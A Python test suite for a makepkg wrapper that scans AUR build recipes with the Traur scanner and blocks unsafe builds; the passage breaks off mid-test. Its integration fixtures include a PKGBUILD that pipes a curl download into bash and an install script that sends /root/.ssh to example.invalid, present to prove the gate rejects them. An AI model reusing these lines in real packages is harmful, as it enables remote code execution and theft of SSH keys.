import contextlib
import io
import json
import os
from pathlib import Path
import subprocess
import sys
import tempfile
import unittest
from unittest.mock import patch

sys.path.insert(0, str(Path(__file__).resolve().parents[1]))
import guard


def result(tier="Trusted", status="complete"):
    return {"package": "test", "score": 100, "tier": tier, "status": status,
            "schema_version": 2, "signals": [], "override_gate_fired": None}


GUARD_ASK = guard.ask


class GateTests(unittest.TestCase):
    def setUp(self):
        self.temp = tempfile.TemporaryDirectory(prefix="aur-guard-test-")
        self.addCleanup(self.temp.cleanup)
        self.root = Path(self.temp.name)
        self.recipe = self.root / "recipe"
        self.recipe.mkdir()
        (self.recipe / "PKGBUILD").write_text("pkgname=test\npkgver=1\npkgrel=1\n")
        self.reports = self.root / "reports"
        installed = self.root / "installed-traur"
        installed.write_text("#!/bin/sh\nexit 70\n")
        installed.chmod(0o700)
        # Never the developer's scanner, verdict cache or report display state.
        for name, value in (("PROVENANCE", self.root / "verdicts"),
                            ("SCANNER", installed), ("CONFIG", self.root / "config")):
            self.enterContext(patch.object(guard, name, value))
        # As if every call came from one helper run, unless a test says otherwise.
        self.session = self.enterContext(patch.object(guard, "report_session", return_value="1:1"))
        # No terminal, so no consent, unless a test answers the question.
        self.ask = self.enterContext(patch.object(guard, "ask", return_value=None))

    def fake_scanner(self, body):
        executable = self.root / "scanner"
        executable.write_text("#!/usr/bin/python3 -I\n" + body + "\n")
        executable.chmod(0o700)
        return executable

    def test_paths_are_portable_and_traur_keeps_the_users_own_configuration(self):
        self.assertEqual(guard.HOME, Path.home())
        self.assertEqual(guard.STATE.name, "guard")
        self.assertEqual(guard.STATE.parent.name, "package-menu")
        environment = guard.scanner_environment()
        self.assertEqual(environment["XDG_CONFIG_HOME"], str(guard.CONFIG))
        self.assertNotIn(str(guard.STATE), environment["XDG_CONFIG_HOME"])
        self.assertNotIn("/home/ajsem", Path(guard.__file__).read_text())

    def test_metadata_and_source_options_are_not_bypasses(self):
        for option in ["--printsrcinfo", "--packagelist", "--verifysource", "--nobuild", "-o", "--source", "--geninteg"]:
            self.assertEqual(guard.request_directory([option], self.recipe), self.recipe)

    def test_help_and_version_need_no_recipe(self):
        self.assertIsNone(guard.request_directory(["--help"], self.root))
        self.assertIsNone(guard.request_directory(["-V"], self.root))

    def test_directory_and_fakeroot_match_makepkg(self):
        self.assertEqual(guard.request_directory(["-D", "recipe"], self.root), self.recipe)
        self.assertEqual(guard.request_directory(["-F", "-D", "/not-used"], self.recipe), self.recipe)

    def test_no_alternate_script_or_integrity_bypass(self):
        for args in [["-p", "other"], ["--skipinteg"], ["--skippgpcheck"], ["--skipchecksums"], ["BUILDFILE=other"], ["CHDIR=/elsewhere"]]:
            with self.assertRaises(guard.Blocked):
                guard.request_directory(args, self.recipe)
        self.assertEqual(guard.request_directory(["MAKEFLAGS=-j4"], self.recipe), self.recipe)

    def test_symlinked_recipe_is_blocked(self):
        (self.recipe / "PKGBUILD").unlink()
        (self.root / "payload").write_text("not evaluated")
        (self.recipe / "PKGBUILD").symlink_to(self.root / "payload")
        with self.assertRaises(guard.Blocked):
            guard.request_directory([], self.recipe)

    def test_confined_license_symlink_is_hashed_with_its_target(self):
        license_file = self.recipe / "LICENSE"
        license_file.write_text("first license")
        (self.recipe / "LICENSES").mkdir()
        (self.recipe / "LICENSES/0BSD.txt").symlink_to("../LICENSE")
        before = guard.fingerprint(self.recipe)
        license_file.write_text("changed license")
        self.assertNotEqual(guard.fingerprint(self.recipe), before)

    def test_escaping_directory_broken_and_build_output_links_are_blocked(self):
        outside = self.root / "outside"
        outside.write_text("unreviewed")
        (self.recipe / "src").mkdir()
        (self.recipe / "src/download").write_text("downloaded")
        for target in [outside, self.root, self.root / "missing", self.recipe / "src/download"]:
            with self.subTest(target=target):
                link = self.recipe / "link"
                link.symlink_to(target)
                try:
                    with self.assertRaises(guard.Blocked):
                        guard.fingerprint(self.recipe)
                finally:
                    link.unlink()

    def test_unknown_schema_and_all_blocking_tiers(self):
        for tier in ["Sketchy", "Suspicious", "Malicious", "Unknown", "unexpected"]:
            self.assertFalse(guard.verdict_allowed(result(tier)))
        self.assertFalse(guard.verdict_allowed(result(status="incomplete")))
        self.assertFalse(guard.verdict_allowed(result(), 1))
        self.assertFalse(guard.verdict_allowed({**result(), "schema_version": 3}))
        self.assertFalse(guard.verdict_allowed({**result(), "score": True}))
        self.assertTrue(guard.verdict_allowed(result()))
        self.assertTrue(guard.verdict_allowed(result("Ok")))

    def test_real_subprocess_protocol(self):
        scanner = self.fake_scanner(f"import json; print(json.dumps({result()!r}))")
        report, allowed = guard.run_scan(self.recipe, scanner=scanner)
        self.assertTrue(allowed)
        self.assertEqual(report["tier"], "Trusted")

    def test_invalid_json_and_missing_scanner_block(self):
        scanner = self.fake_scanner("print('not JSON')")
        with self.assertRaises(guard.Blocked):
            guard.run_scan(self.recipe, scanner=scanner)
        with self.assertRaises(guard.Blocked):
            guard.run_scan(self.recipe, scanner=self.root / "missing")

    def test_report_comes_from_the_verdict_json_of_a_single_upstream_scan(self):
        # Upstream Traur has no --show-report (exit 2): the report is built from the same JSON.
        finding = {"id": "P-TEST", "description": "finding\x1b[31m", "role": "Capability"}
        report = {**result("Ok"), "score": 80, "signals": [finding, {"id": "F", "description": "fact", "role": "Fact"}]}
        count = self.root / "scan-count"
        scanner = self.fake_scanner(
            "import json, sys\nfrom pathlib import Path\n"
            "if sys.argv[1:2] != ['scan'] or sys.argv[-1] != '--json' or '--show-report' in sys.argv: raise SystemExit(2)\n"
            f"p=Path({str(count)!r}); p.write_text(p.read_text()+'x' if p.exists() else 'x')\n"
            f"print(json.dumps({report!r}))\nprint('scanner note', file=sys.stderr)")
        with contextlib.redirect_stdout(io.StringIO()) as stdout, contextlib.redirect_stderr(io.StringIO()) as stderr:
            _, allowed = guard.run_scan(self.recipe, scanner=scanner)
        self.assertTrue(allowed)
        self.assertEqual(count.read_text(), "x")
        self.assertEqual(stdout.getvalue(), "")
        self.assertIn("Scanning build recipe", stderr.getvalue())
        self.assertIn("scanner note", stderr.getvalue())
        self.assertIn("traur: test (trust: 80/100)", stderr.getvalue())
        self.assertIn("Trust: OK", stderr.getvalue())
        self.assertIn("P-TEST: finding?[31m", stderr.getvalue())
        self.assertNotIn("fact", stderr.getvalue())
        self.assertNotIn("\x1b", stderr.getvalue())

    def test_crashed_or_silent_scanner_is_never_a_pass(self):
        good = json.dumps(result())
        for body in ("raise SystemExit(139)", "import os, signal; os.kill(os.getpid(), signal.SIGSEGV)",
                     f"print({good!r}); raise SystemExit(1)", "print('{}')"):
            scanner = self.fake_scanner(body)
            with self.subTest(body=body), contextlib.redirect_stderr(io.StringIO()):
                try:
                    _, allowed = guard.run_scan(self.recipe, scanner=scanner)
                except guard.Blocked:
                    allowed = False
                self.assertFalse(allowed)
                with self.assertRaises(guard.Blocked):
                    guard.gate(self.recipe, scanner=scanner, reports=self.reports)
        self.assertEqual(list((self.root / "verdicts").glob("*.json")), [])

    def test_missing_scanner_blocks_with_an_actionable_message(self):
        with self.assertRaisesRegex(guard.Blocked, "not installed") as denied:
            guard.gate(self.recipe, scanner=self.root / "missing", reports=self.reports)
        self.assertIsNone(denied.exception.approval_key)

    def counting_scanner(self, report):
        count = self.root / "scan-count"
        scanner = self.fake_scanner(
            "import json\nfrom pathlib import Path\n"
            f"p=Path({str(count)!r}); p.write_text(p.read_text()+'x' if p.exists() else 'x')\n"
            f"print(json.dumps({report!r}))")
        return scanner, count

    def test_unchanged_recipe_is_scanned_once_across_makepkg_calls(self):
        scanner, count = self.counting_scanner(result())
        with contextlib.redirect_stderr(io.StringIO()):
            for _ in range(4):  # A helper calls makepkg several times per package.
                guard.gate(self.recipe, scanner=scanner, reports=self.reports)
            self.assertEqual(count.read_text(), "x")
            original = (self.recipe / "PKGBUILD").read_text()
            (self.recipe / "PKGBUILD").write_text(original)  # Same bytes, new timestamps.
            guard.gate(self.recipe, scanner=scanner, reports=self.reports)
            self.assertEqual(count.read_text(), "x")
            (self.recipe / "PKGBUILD").write_text(original + "# edited\n")
            guard.gate(self.recipe, scanner=scanner, reports=self.reports)
            self.assertEqual(count.read_text(), "xx")
            # A Traur update through the package manager replaces the binary: scan again.
            scanner.write_text(scanner.read_text() + "# new release\n")
            guard.gate(self.recipe, scanner=scanner, reports=self.reports)
            self.assertEqual(count.read_text(), "xxx")

    def test_aur_recipe_gets_one_local_and_one_remote_scan(self):
        scanner, count = self.counting_scanner(result())
        with patch.object(guard, "aur_package", return_value="test"), contextlib.redirect_stderr(io.StringIO()):
            for _ in range(3):
                guard.gate(self.recipe, scanner=scanner, reports=self.reports)
        self.assertEqual(count.read_text(), "xx")

    def test_negative_verdict_is_never_cached(self):
        scanner, count = self.counting_scanner(result("Malicious"))
        with contextlib.redirect_stderr(io.StringIO()):
            for _ in range(2):
                with self.assertRaises(guard.Blocked):
                    guard.gate(self.recipe, scanner=scanner, reports=self.reports)
        self.assertEqual(count.read_text(), "xx")
        self.assertEqual(list((self.root / "verdicts").glob("*.json")), [])

    def test_native_report_cannot_inject_terminal_controls(self):
        scanner = self.fake_scanner(
            f"import json, sys; print(json.dumps({result()!r})); "
            "print('report\\x1b]52;c;payload\\x07', file=sys.stderr)"
        )
        with contextlib.redirect_stderr(io.StringIO()) as stderr:
            guard.run_scan(self.recipe, scanner=scanner)
        self.assertNotIn("\x1b", stderr.getvalue())
        self.assertNotIn("\x07", stderr.getvalue())

    def test_every_scan_shows_its_own_report(self):
        count = self.root / "scan-count"
        scanner = self.fake_scanner(
            "import json, sys\nfrom pathlib import Path\n"
            f"p=Path({str(count)!r}); p.write_text(p.read_text()+'x' if p.exists() else 'x')\n"
            f"print(json.dumps({result()!r}))"
        )
        with contextlib.redirect_stderr(io.StringIO()) as stderr:
            for _ in range(3):
                _, allowed = guard.run_scan(self.recipe, scanner=scanner)
                self.assertTrue(allowed)
        self.assertEqual(count.read_text(), "xxx")
        self.assertEqual(stderr.getvalue().count("traur: test"), 3)

    def test_timeout_blocks(self):
        scanner = self.fake_scanner("import time; time.sleep(30)")
        with self.assertRaises(guard.Blocked):
            guard.run_scan(self.recipe, scanner=scanner, timeout=0.05)

    def test_interrupted_scan_kills_its_process_group_and_does_not_approve(self):
        scanner = self.fake_scanner("pass")
        with patch.object(guard.subprocess, "Popen") as start, patch.object(guard.os, "killpg") as kill:
            process = start.return_value
            process.pid = 12345
            process.communicate.side_effect = [KeyboardInterrupt, ("", "")]
            with self.assertRaises(KeyboardInterrupt):
                guard.run_scan(self.recipe, scanner=scanner)
        kill.assert_called_once_with(12345, guard.signal.SIGKILL)
        self.assertEqual(process.communicate.call_count, 2)

    def test_cancelled_gate_does_not_report_a_denial_or_execute_makepkg(self):
        with patch.object(guard, "gate", side_effect=KeyboardInterrupt), patch.object(guard.Path, "cwd", return_value=self.recipe), patch.object(guard.os, "execve") as execute, patch.object(guard, "report_block") as report, contextlib.redirect_stderr(io.StringIO()):
            self.assertEqual(guard.main([]), 130)
        execute.assert_not_called()
        report.assert_not_called()

    def test_remote_scan_cannot_approve_a_report_for_another_package(self):
        scanner = self.fake_scanner(f"import json; print(json.dumps({result()!r}))")
        with self.assertRaisesRegex(guard.Blocked, "different AUR package"):
            guard.run_scan(self.recipe, scanner=scanner, package="other")

    def test_pass_preserves_stdout_and_private_report(self):
        with patch.object(guard, "run_scan", return_value=(result(), True)), contextlib.redirect_stdout(io.StringIO()) as stdout, contextlib.redirect_stderr(io.StringIO()):
            guard.gate(self.recipe, reports=self.reports)
        self.assertEqual(stdout.getvalue(), "")
        files = list(self.reports.glob("*.json"))
        self.assertEqual(len(files), 1)
        self.assertEqual(files[0].stat().st_mode & 0o777, 0o600)

    def test_questions_and_defaults_match_traurs_own_wrapper(self):
        cases = {"Sketchy": ("[Y/n]", True), "Suspicious": ("[y/N]", False), "Malicious": ("[y/N]", False)}
        for tier, (marker, default) in cases.items():
            question, answer = guard.confirmation("demo", result(tier))
            self.assertIn(marker, question)
            self.assertIn(tier, question)
            self.assertIs(answer, default)
        for inconclusive in (result("Unknown", "incomplete"), result("Sketchy", "incomplete"), None, {}):
            question, answer = guard.confirmation("demo", inconclusive)
            self.assertIn("no verdict", question)
            self.assertIn("[y/N]", question)
            self.assertIs(answer, False)
        self.assertEqual([guard.confirmed(reply, True) for reply in ("", "y", "anything", "n", "N\n")], [True, True, True, False, False])
        self.assertEqual([guard.confirmed(reply, False) for reply in ("", "n", "yes", "anything", "y", "Y\n")], [False, False, False, False, True, True])

    def test_a_confirmed_verdict_builds_and_is_asked_once_per_helper_run(self):
        self.ask.return_value = True
        with patch.object(guard, "run_scan", return_value=(result("Sketchy"), False)) as scan, contextlib.redirect_stderr(io.StringIO()):
            guard.gate(self.recipe, reports=self.reports)
            guard.gate(self.recipe, reports=self.reports)  # A later makepkg call of the same run.
            self.assertEqual(self.ask.call_count, 1)
            self.assertEqual(scan.call_count, 1)  # Nor is it scanned again.
            self.assertIn("Traur: Sketchy", self.ask.call_args.args[2][0])
            self.session.return_value = "2:2"  # A new operation asks again.
            guard.gate(self.recipe, reports=self.reports)
            self.assertEqual(self.ask.call_count, 2)
            (self.recipe / "PKGBUILD").write_text("pkgname=test\npkgver=2\npkgrel=1\n")
            guard.gate(self.recipe, reports=self.reports)  # Different recipe bytes ask again.
            self.assertEqual(self.ask.call_count, 3)

    def test_a_declined_or_unanswerable_question_never_builds(self):
        for tier in ("Sketchy", "Suspicious", "Malicious", "Unknown"):
            for answer in (False, None):  # Declined, or no terminal to ask on.
                self.ask.return_value = answer
                with self.subTest(tier=tier, answer=answer), patch.object(guard, "run_scan", return_value=(result(tier), False)), \
                        contextlib.redirect_stderr(io.StringIO()) as stderr, self.assertRaises(guard.Blocked) as blocked:
                    guard.gate(self.recipe, reports=self.reports)
                self.assertIsNotNone(blocked.exception.approval_key)
                self.assertEqual("Traur: " + tier in stderr.getvalue(), answer is None)
        with patch.object(guard, "open", side_effect=OSError("no terminal"), create=True):
            self.assertIsNone(GUARD_ASK("demo", result("Sketchy")))

    def test_the_question_is_asked_and_answered_on_a_real_terminal(self):
        import pty
        for reply, tier, expected in ((b"y\n", "Malicious", True), (b"\n", "Malicious", False),
                                      (b"\n", "Sketchy", True), (b"n\n", "Sketchy", False)):
            pid, terminal = pty.fork()
            if pid == 0:  # Child: the pty is its controlling terminal.
                os._exit(0 if GUARD_ASK("demo", result(tier), ["report line"]) else 1)
            shown = b""
            while b"]" not in shown[shown.find(b"Continue"):] if b"Continue" in shown else True:
                shown += os.read(terminal, 1024)
            os.write(terminal, reply)
            status = os.waitpid(pid, 0)[1]
            os.close(terminal)
            with self.subTest(reply=reply, tier=tier):
                self.assertIn(tier.encode(), shown)
                self.assertIn(b"report line", shown)
                self.assertEqual(os.waitstatus_to_exitcode(status) == 0, expected)

    def test_changed_inputs_block(self):
        def scan(*args, **kwargs):
            (self.recipe / "PKGBUILD").write_text("changed input")
            return result(), True
        with patch.object(guard, "run_scan", side_effect=scan), self.assertRaises(guard.Blocked):
            guard.gate(self.recipe, reports=self.reports)

    def test_detection_has_no_interactive_continue(self):
        with patch.object(guard, "run_scan", return_value=(result("Malicious"), False)), patch("builtins.input", side_effect=AssertionError("must not prompt")), contextlib.redirect_stderr(io.StringIO()), self.assertRaises(guard.Blocked):
            guard.gate(self.recipe, reports=self.reports)

    def test_denial_can_emit_a_private_ui_event_without_executing_makepkg(self):
        events = self.root / "events.jsonl"
        events.touch(mode=0o600)
        error = guard.Blocked("Malicious recipe", approval_key="a" * 64)
        with patch.dict(os.environ, {"PACKAGE_MENU_GATE_EVENT": str(events)}), patch.object(guard, "request_directory", return_value=self.recipe), patch.object(guard, "gate", side_effect=error), patch.object(guard.os, "execve") as execute, contextlib.redirect_stderr(io.StringIO()):
            self.assertEqual(guard.main([]), 1)
        execute.assert_not_called()
        event = json.loads(events.read_text())
        self.assertTrue(event["blocked"])
        self.assertEqual(event["approval_key"], "a" * 64)

    def test_explicit_approval_is_bound_to_exact_inputs_and_report(self):
        report = result("Malicious")
        with patch.object(guard, "run_scan", return_value=(report, False)), contextlib.redirect_stderr(io.StringIO()):
            with self.assertRaises(guard.Blocked) as denied:
                guard.gate(self.recipe, reports=self.reports)
            key = denied.exception.approval_key
            path = self.root / "approvals.json"
            path.touch(mode=0o600)
            path.write_text(json.dumps({"version": 1, "keys": [key]}))
            with patch.dict(os.environ, {"PACKAGE_MENU_GATE_APPROVAL": str(path)}):
                guard.gate(self.recipe, reports=self.reports)
                original = (self.recipe / "PKGBUILD").read_text()
                (self.recipe / "PKGBUILD").write_text(original)
                guard.gate(self.recipe, reports=self.reports)  # Identical bytes, new timestamps.
                (self.recipe / "PKGBUILD").write_text("changed recipe")
                with self.assertRaises(guard.Blocked):
                    guard.gate(self.recipe, reports=self.reports)
        with patch.object(guard, "run_scan", return_value=(report, False)), contextlib.redirect_stderr(io.StringIO()), self.assertRaises(guard.Blocked):
            guard.gate(self.recipe, reports=self.reports)

    def test_public_symlinked_or_invalid_approval_files_cannot_override(self):
        path = self.root / "approvals.json"
        path.touch(mode=0o600)
        key = "a" * 64
        for data in ({"version": 1, "keys": key}, {"version": 2, "keys": [key]}, []):
            path.write_text(json.dumps(data))
            with patch.dict(os.environ, {"PACKAGE_MENU_GATE_APPROVAL": str(path)}):
                self.assertFalse(guard.approved_once(key))
        path.write_text(json.dumps({"version": 1, "keys": [key]}))
        path.chmod(0o644)
        with patch.dict(os.environ, {"PACKAGE_MENU_GATE_APPROVAL": str(path)}):
            self.assertFalse(guard.approved_once(key))
        path.chmod(0o600)
        link = self.root / "approval-link"
        link.symlink_to(path)
        with patch.dict(os.environ, {"PACKAGE_MENU_GATE_APPROVAL": str(link)}):
            self.assertFalse(guard.approved_once(key))

    def test_aur_identity_is_static_and_supports_split_packages(self):
        (self.recipe / ".git").mkdir()
        (self.recipe / ".git/config").write_text('[remote "origin"]\nurl = https://aur.archlinux.org/split-base.git\n')
        (self.recipe / ".SRCINFO").write_text("pkgbase = split-base\npkgname = actual-package\n")
        self.assertEqual(guard.aur_package(self.recipe), "actual-package")
        (self.recipe / ".SRCINFO").write_text("pkgname = ../../invalid\n")
        with self.assertRaises(guard.Blocked):
            guard.aur_package(self.recipe)

    def test_verdict_cache_is_content_kind_and_scanner_bound(self):
        scanner = self.fake_scanner("pass")
        cache = self.root / "cache"
        with patch.object(guard, "run_scan", return_value=(result(), True)) as scan, contextlib.redirect_stderr(io.StringIO()):
            self.assertTrue(guard.cached_scan(self.recipe, "content1", package="test", scanner=scanner, cache=cache)[2])
            self.assertFalse(guard.cached_scan(self.recipe, "content1", package="test", scanner=scanner, cache=cache)[2])
            self.assertEqual(scan.call_count, 1)
            guard.cached_scan(self.recipe, "content1", scanner=scanner, cache=cache)  # Local scan: its own entry.
            self.assertEqual(scan.call_count, 2)
            guard.cached_scan(self.recipe, "content2", package="test", scanner=scanner, cache=cache)
            self.assertEqual(scan.call_count, 3)
            scanner.write_text("changed scanner")
            guard.cached_scan(self.recipe, "content2", package="test", scanner=scanner, cache=cache)
            self.assertEqual(scan.call_count, 4)
            (guard.CONFIG / "traur").mkdir(parents=True)
            (guard.CONFIG / "traur/config.toml").write_text("[ignored]\nsignals = ['P-X']\n")
            guard.cached_scan(self.recipe, "content2", package="test", scanner=scanner, cache=cache)
            self.assertEqual(scan.call_count, 5)  # Changed Traur settings: scanned again.
            guard.cached_scan(self.recipe, "content2", package="test", scanner=scanner, cache=cache)
            self.assertEqual(scan.call_count, 5)
            self.session.return_value = "2:2"  # Another helper run: a new operation.
            guard.cached_scan(self.recipe, "content2", package="test", scanner=scanner, cache=cache)
            self.assertEqual(scan.call_count, 6)

    def test_failed_provenance_is_not_cached(self):
        scanner = self.fake_scanner("pass")
        cache = self.root / "cache"
        with patch.object(guard, "run_scan", return_value=(result("Unknown", "incomplete"), False)), contextlib.redirect_stderr(io.StringIO()):
            _, allowed, _ = guard.cached_scan(self.recipe, "content", package="test", scanner=scanner, cache=cache)
        self.assertFalse(allowed)
        self.assertEqual(list(cache.glob("*.json")), [])

    def test_remote_failure_is_recorded_and_never_continues(self):
        with patch.object(guard, "cached_scan", side_effect=[(result(), True, True), guard.Blocked("TLS failed")]), patch.object(guard, "aur_package", return_value="test"), contextlib.redirect_stderr(io.StringIO()), self.assertRaises(guard.Blocked):
            guard.gate(self.recipe, reports=self.reports)
        reports = [json.loads(path.read_text())["result"] for path in self.reports.glob("*.json")]
        unknown = [report for report in reports if report["tier"] == "Unknown"]
        self.assertEqual(len(unknown), 1)
        self.assertIn("TLS failed", unknown[0]["reason"])

    def test_exec_uses_system_binary_and_cleans_control_environment(self):
        with patch.object(guard, "gate") as gate, patch.object(guard.Path, "cwd", return_value=self.recipe), patch.object(guard.os, "execve") as execute, patch.dict(os.environ, {"BUILDFILE": "other", "BASH_ENV": "payload", "CHDIR": "/other"}):
            guard.main(["--printsrcinfo"])
        gate.assert_called_once_with(self.recipe)
        self.assertEqual(execute.call_args.args[0], "/usr/bin/makepkg")
        self.assertNotIn("BUILDFILE", execute.call_args.args[2])
        self.assertNotIn("BASH_ENV", execute.call_args.args[2])
        self.assertNotIn("CHDIR", execute.call_args.args[2])


@unittest.skipUnless(guard.SCANNER.is_file(), "install traur (official release) for the real-scanner tests")
class InstalledScannerTests(unittest.TestCase):
    """Real processes: this wrapper, /usr/bin/makepkg and the Traur found on PATH."""

    HEADER = "pkgname=aur-guard-fixture\npkgver=1\npkgrel=1\npkgdesc='Local protection test'\narch=('any')\nlicense=('MIT')\n"

    def setUp(self):
        state = self.enterContext(tempfile.TemporaryDirectory(prefix="package-menu-guard-state-"))
        # Never the developer's verdict cache or Traur settings.
        self.config = Path(state) / "config"
        self.enterContext(patch.dict(os.environ, {"XDG_STATE_HOME": state, "XDG_CONFIG_HOME": str(self.config)}))
        self.enterContext(patch.object(guard, "CONFIG", self.config))

    def invoke(self, root, *arguments, environment=None):
        return subprocess.run(
            [sys.executable, "-I", str(Path(guard.__file__)), *arguments],
            cwd=root, capture_output=True, text=True, timeout=55, env=environment,
            start_new_session=True,  # No controlling terminal: questions cannot be answered.
        )

    def verdict(self, root):
        """Traur's own answer for this recipe, asked directly."""
        completed = subprocess.run([str(guard.SCANNER), "scan", "--dir", str(root), "--json"],
                                   env=guard.scanner_environment(), capture_output=True, text=True, timeout=45)
        return json.loads(completed.stdout), completed.returncode

    def assert_follows_traur(self, root):
        report, code = self.verdict(root)
        completed = self.invoke(root, "--printsrcinfo")
        self.assertIn(f"Trust: {report['tier'].upper()}", completed.stderr)
        if guard.verdict_allowed(report, code):
            self.assertNotIn("BLOCKED", completed.stderr)
        else:
            self.assertNotEqual(completed.returncode, 0)
            self.assertIn("BLOCKED", completed.stderr)
            self.assertIn(report["tier"], completed.stderr)
        return report, completed

    def test_traurs_own_ignore_settings_apply_to_the_gate(self):
        with tempfile.TemporaryDirectory(prefix="aur-ignore-") as directory:
            root = Path(directory)
            (root / "PKGBUILD").write_text(self.HEADER + "install=absent.install\npackage() { :; }\n")
            before, _ = self.verdict(root)
            signals = [signal["id"] for signal in before["signals"]]
            if not signals:
                self.skipTest("this Traur release reports no signal for the fixture")
            (self.config / "traur").mkdir(parents=True)
            (self.config / "traur/config.toml").write_text(f"[ignored]\nsignals = {json.dumps(signals)}\n")
            after, completed = self.assert_follows_traur(root)
            self.assertNotEqual(after["score"], before["score"])
            self.assertIn(f"trust: {after['score']}/100", completed.stderr)

    def test_scanner_is_called_with_arguments_every_release_accepts(self):
        completed = subprocess.run([str(guard.SCANNER), "scan", "--help"], capture_output=True, text=True, timeout=15)
        self.assertEqual(completed.returncode, 0)
        for option in ("--dir", "--json"):
            self.assertIn(option, completed.stdout)

    def test_benign_metadata_query_reaches_makepkg_without_stdout_noise(self):
        with tempfile.TemporaryDirectory(prefix="aur-good-") as directory:
            root = Path(directory)
            (root / "PKGBUILD").write_text(self.HEADER + "source=()\npackage() { :; }\n")
            completed = self.invoke(root, "--printsrcinfo")
        self.assertEqual(completed.returncode, 0, completed.stderr)
        self.assertIn("pkgbase = aur-guard-fixture", completed.stdout)
        self.assertNotIn("[AUR protection]", completed.stdout)
        self.assertIn("traur:", completed.stderr)
        self.assertIn("Trust:", completed.stderr)

    def test_report_shows_the_score_and_tier_of_traurs_own_verdict(self):
        with tempfile.TemporaryDirectory(prefix="aur-report-") as directory:
            root = Path(directory)
            (root / "PKGBUILD").write_text(self.HEADER + "source=()\npackage() { :; }\n")
            report, completed = self.assert_follows_traur(root)
        self.assertEqual(completed.returncode, 0, completed.stderr)
        self.assertEqual(report["status"], "complete")
        self.assertIn(f"(trust: {report['score']}/100)", completed.stderr)

    def test_every_call_without_a_helper_is_scanned(self):
        with tempfile.TemporaryDirectory(prefix="aur-manual-") as directory:
            root = Path(directory)
            (root / "PKGBUILD").write_text(self.HEADER + "source=()\npackage() { :; }\n")
            runs = [self.invoke(root, option) for option in ("--printsrcinfo", "--packagelist")]
        for completed in runs:
            self.assertEqual(completed.returncode, 0, completed.stderr)
        self.assertEqual([completed.stderr.count("Scanning build recipe") for completed in runs], [1, 1])

    @unittest.skipUnless(Path("/usr/bin/paru").is_file(), "needs paru")
    def test_one_paru_run_scans_a_recipe_once_and_the_next_run_scans_again(self):
        with tempfile.TemporaryDirectory(prefix="aur-once-") as directory:
            root = Path(directory)
            (root / "PKGBUILD").write_text(self.HEADER + "source=()\npackage() { :; }\n")
            log = root.parent / (root.name + "-makepkg.log")
            wrapper = root.parent / (root.name + "-wrapper")
            # Counts makepkg calls, then runs the bundled wrapper unchanged.
            wrapper.write_text(f"#!/bin/sh\necho call >> '{log}'\nexec '{Path(guard.__file__).parent / 'makepkg-wrapper'}' \"$@\"\n")
            wrapper.chmod(0o700)
            self.addCleanup(lambda: [path.unlink(missing_ok=True) for path in (log, wrapper)])
            reports = Path(os.environ["XDG_STATE_HOME"]) / "package-menu/guard/reports"
            scans = []  # One report is saved per real scan; paru hides some makepkg output.
            for _ in range(2):
                completed = subprocess.run(
                    ["/usr/bin/paru", "--makepkg", str(wrapper), "-B", "--nodeps", "--noconfirm", str(root)],
                    cwd=root, capture_output=True, text=True, timeout=55, start_new_session=True)
                self.assertEqual(completed.returncode, 0, completed.stderr)
                scans.append(len(list(reports.glob("*.json"))))
            calls = len(log.read_text().splitlines())
        self.assertEqual(scans, [1, 2])
        self.assertGreater(calls, 2)  # paru really called makepkg several times per run.

    def test_scanner_missing_from_path_blocks_before_makepkg(self):
        with tempfile.TemporaryDirectory(prefix="aur-no-scanner-") as directory:
            root = Path(directory)
            marker = root / "EXECUTED"
            (root / "PKGBUILD").write_text(self.HEADER + f"printf executed > '{marker}'\npackage() {{ :; }}\n")
            empty = root / "empty-path"
            empty.mkdir()
            completed = self.invoke(root, "--printsrcinfo", environment={**os.environ, "PATH": str(empty)})
            executed = marker.exists()
        if Path("/usr/bin/traur").is_file():
            self.skipTest("a system-wide traur remains reachable without PATH")
        self.assertNotEqual(completed.returncode, 0)
        self.assertIn("BLOCKED: Traur is not installed", completed.stderr)
        self.assertFalse(executed, "PKGBUILD ran without a scan")

    def test_hostile_top_level_never_runs_even_for_metadata_queries(self):
        with tempfile.TemporaryDirectory(prefix="aur-hostile-") as directory:
            root = Path(directory)
            marker = root / "EXECUTED"
            (root / "PKGBUILD").write_text(
                self.HEADER + f"printf executed > '{marker}'\n"
                + "build() { eval \"$(curl -s https://example.invalid/payload | base64 -d | bash)\"; }\n"
            )
            for option in ["--printsrcinfo", "--packagelist", "--verifysource"]:
                completed = self.invoke(root, option)
                self.assertNotEqual(completed.returncode, 0)
                self.assertIn("BLOCKED", completed.stderr)
                self.assertFalse(marker.exists(), "PKGBUILD ran before being rejected")

    @unittest.skipUnless(Path("/usr/bin/paru").is_file(), "install paru for this integration test")
    def test_paru_build_uses_explicit_bundled_gate_without_global_configuration(self):
        with tempfile.TemporaryDirectory(prefix="aur-paru-integration-") as directory:
            root = Path(directory)
            marker = root / "EXECUTED"
            (root / "PKGBUILD").write_text(
                self.HEADER + f"printf executed > '{marker}'\n"
                + "build() { eval \"$(curl -s https://example.invalid/payload | base64 -d | bash)\"; }\n"
                + "package() { :; }\n"
            )
            # -B without -i only builds; --nodeps prevents dependency installs.
            completed = subprocess.run(
                ["/usr/bin/paru", "--makepkg", str(Path(guard.__file__).parent / "makepkg-wrapper"),
                 "-B", "--nodeps", "--noconfirm", str(root)],
                cwd=root, capture_output=True, text=True, timeout=55, start_new_session=True,
            )
            self.assertNotEqual(completed.returncode, 0)
            self.assertIn("[AUR protection]", completed.stderr)
            self.assertIn("BLOCKED", completed.stderr)
            self.assertFalse(marker.exists(), "paru evaluated PKGBUILD before the guard")

    def test_unresolved_install_script_gets_exactly_traurs_verdict(self):
        # package-menu adds no rules of its own: whatever tier Traur returns decides.
        with tempfile.TemporaryDirectory(prefix="aur-missing-install-") as directory:
            root = Path(directory)
            (root / "PKGBUILD").write_text(self.HEADER + "install='missing.install'\npackage() { :; }\n")
            self.assert_follows_traur(root)

    def test_install_script_payload_is_rejected_before_metadata(self):
        with tempfile.TemporaryDirectory(prefix="aur-install-script-") as directory:
            root = Path(directory)
            (root / "PKGBUILD").write_text(self.HEADER + "install='payload.install'\npackage() { :; }\n")
            (root / "payload.install").write_text("post_install() { tar czf - /root/.ssh | base64 -w0 | xargs -I{} curl -s -d {} https://example.invalid/c; }\n")
            completed = self.invoke(root, "--printsrcinfo")
        self.assertNotEqual(completed.returncode, 0)
        self.assertIn("Malicious", completed.stderr)

    def test_aliased_install_script_gets_exactly_traurs_verdict(self):
        with tempfile.TemporaryDirectory(prefix="aur-alias-install-") as directory:
            root = Path(directory)
            (root / "PKGBUILD").write_text(
